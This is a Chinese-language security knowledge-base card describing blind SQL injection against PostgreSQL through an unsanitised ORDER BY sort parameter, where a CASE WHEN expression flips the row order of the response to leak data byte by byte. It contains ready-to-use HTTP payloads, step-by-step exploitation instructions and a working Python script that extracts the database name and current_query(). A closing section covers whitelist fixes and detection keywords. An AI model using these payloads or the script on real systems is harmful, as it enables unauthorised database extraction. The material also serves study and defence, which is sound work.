---
id: web-generic-sqli-postgresql-order-by-case-order-flip-blind
title: PostgreSQL ORDER BY CASE WHEN 排序翻转盲注：以结果行序为布尔 oracle 逐字节拖库
type: scenario
domain: web
path: web/generic/sqli
technique: postgresql-order-by-case-order-flip-blind
tags:
- sqli
- postgresql
- order-by
- blind
- boolean-based
- case-when
- oracle
- current-query
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:38:37+08:00'
  notes: 已对照原文及全部图片核对，升降序确认注入点与CASE翻转行序oracle与db-fiddle截图一致，current_query利用成立
url: /docs/web/generic/sqli/web-generic-sqli-postgresql-order-by-case-order-flip-blind/
draft: false
kb_aliases:
- ORDER BY 排序翻转盲注
- CASE WHEN 换列排序
- 结果行序 oracle
- 排序参数布尔盲注
- current_query 回显当前语句
- 升降序判断注入点
---

# 一句话结论

当排序参数被直接拼进 `ORDER BY` 且接口按该参数返回排好序的行时，可以注入 `ORDER BY CASE WHEN (<布尔条件>) THEN 列A ELSE 列B END`：条件为真按列A排序、为假按列B排序，两种排序下返回的行序不同。把"响应行序更接近哪条基线"当作布尔 oracle，就能在不使用 UNION、报错或 `pg_sleep` 的情况下逐字节提取库名、表名、表数据乃至 `current_query()` 返回的当前语句文本。

# 原理

- 注入点位于 `ORDER BY` 后的排序键表达式，PostgreSQL 允许排序键是任意表达式，包括带子查询的 `CASE WHEN`。
- `CASE WHEN (cond) THEN colA ELSE colB END` 要求两个分支类型兼容（如两个 text 列）。条件为真时整列按 colA 排序，为假时按 colB 排序；只要两列的排序结果不同，响应中行的顺序（首行、价格序列等）就可区分真假。
- oracle 的建立：先分别请求 `order=colA` 和 `order=colB`，记录两种稳定排序下的响应前缀/首行作为 true/false 基线；之后每次构造 `ascii(substr(expr, i, 1)) = n` 放进条件，按响应更接近哪条基线判断当前字节。
- 为什么先做升降序：传 `order=price asc` 与 `order=price desc` 观察行序反转，可确认该参数被原样拼接进 ORDER BY 而非列名白名单映射，同时确认可观测通道成立。
- `current_query()` 返回当前会话正在执行的完整语句文本（含注释），在 PostgreSQL 上可直接作为子查询使用。它既能用来观察拼接后的真实 SQL（判断 WAF 删改了什么、原查询长什么样），也可能直接带出藏在语句注释/字面量里的目标字符串。
- 该 oracle 不依赖时间函数或错误回显：`pg_sleep` 被禁用、报错被吞、UNION 被过滤时仍然可用；代价是必须有至少两个排序结果可区分的列，且响应行序可观测。

# 触发条件

- `order`/`sort`/`orderby` 一类参数未经白名单映射直接拼接到 `ORDER BY` 之后，注入值可放表达式。
- 响应按排序返回多行，且行序在响应中可观测（JSON 数组、表格、首行字段等）。
- 原查询或可控参数能提供至少两个排序结果不同的同类型列作为 CASE 两分支，或可用列与常量组合。
- 数据库为 PostgreSQL（`current_query()`、`substr`/`ascii` 语法）；其他数据库需换成对应函数但思路相同。

# 利用步骤

1. **确认注入**：对排序参数分别传升序/降序或不同列名，观察返回行序是否随之变化。
2. **选 CASE 两分支**：从接口暴露的列中挑一对排序结果稳定的列（如两个文本列）；可先各请求一次作为 true/false 基线。
3. **确认数据库类型**：在条件里放入 PostgreSQL 特有函数（如 `current_database()`、`version()`）比较结果，或直接读 `current_query()` 观察语句特征。
4. **逐字节提取**：对目标表达式构造 `case when (ascii(substr(expr, i, 1)) = n) then colA else colB end`，枚举字符集，按响应基线判断；`current_database()` → `information_schema.tables` → 目标表列。
5. **读当前语句**：`current_query()` 可确认实际执行的 SQL 文本，也用于发现被 WAF 改写/删除的片段；若目标字符串就在语句注释中则直接带出。
6. **跨表读取**：把子查询指向业务表任意列，按同一 oracle 继续逐字节还原。

# PoC

```http
GET /query?col1=price&order=price%20asc
GET /query?col1=price&order=price%20desc
GET /query?col1=price&order=case%20when%20(ascii(substr(current_database(),1,1))=109)%20then%20category%20else%20description%20end
```

响应为 JSON 行数组时，真实/假分支对应两种不同的行序基线（例如首行价格的取值不同）：

```python
import requests, string

url = "http://target/query"
TRUE_PREFIX  = ...  # 预先用 order=category 采样
FALSE_PREFIX = ...  # 预先用 order=description 采样

def oracle(expr: str) -> bool:
    payload = f"?col1=price&order=case when ({expr}) then category else description end"
    return requests.get(url + payload).text.startswith(TRUE_PREFIX)

def extract(expr: str, charset=string.printable) -> str:
    out = ""
    for i in range(1, 512):
        for ch in charset:
            if oracle(f"ascii(substr({expr}, {i}, 1)) = {ord(ch)}"):
                out += ch
                break
        else:
            break
    return out

print(extract("current_database()"))
print(extract("current_query()"))
```

# 变体与关联

- 两分支可换成同类型的任意两列或常量（`THEN 1 ELSE 2 END` 需要可排序），文本列须同类型或显式转换；只有一个可用列时可用 `THEN col ELSE (SELECT ...) END` 制造差异。
- 排序方向可叠加：`ORDER BY <CASE 表达式> DESC`、多列排序中插入 CASE 均可改变可见行序。
- 时间型同类手法：[[web-generic-sqli-postgresql-clause-blind-extraction]]（ORDER BY 中依赖 `pg_sleep` 的时延通道）；本卡是不依赖时间函数的行序通道，`pg_sleep` 被禁用时仍成立。
- 字典序排序盲注对照：[[web-generic-sqli-order-by-union-lexicographic-blind]]（MySQL，UNION 行与真实行比较后看首行回显）。
- 其他 PostgreSQL 绕过与利用：[[web-generic-sqli-postgresql-syntax-waf-bypass]]、[[web-generic-sqli-postgres-json-column-enum]]。
- 边界：接口只返回第一行且两分支首行恰好相同、排序被应用层白名单映射、结果集为空或行数太少时 oracle 失效；可改用时间/报错通道。

# 检测与防御

- 修复：排序字段与方向一律白名单映射（`sort=price` → 固定列名），不要拼接用户输入；ORDER BY 无法参数化，映射是唯一可靠方式。
- 加固：数据库账号最小权限（本手法只需读权限即可拖库，权限控制只能限制读到的数据范围）；开启 `log_statement=all`/慢查询审计，关注 `ORDER BY` 后出现 `CASE`、`ascii(`、`substr(`、`current_query`、子查询的语句。
- 检测：同一接口短时间大量结构相似、仅 ASCII 比较值不同的请求；`order` 参数出现 `case when`、`ascii`、`substr`、`current_database`、`current_query`、`information_schema` 等特征；WAF 应对参数做 SQL 词法归一化后匹配。
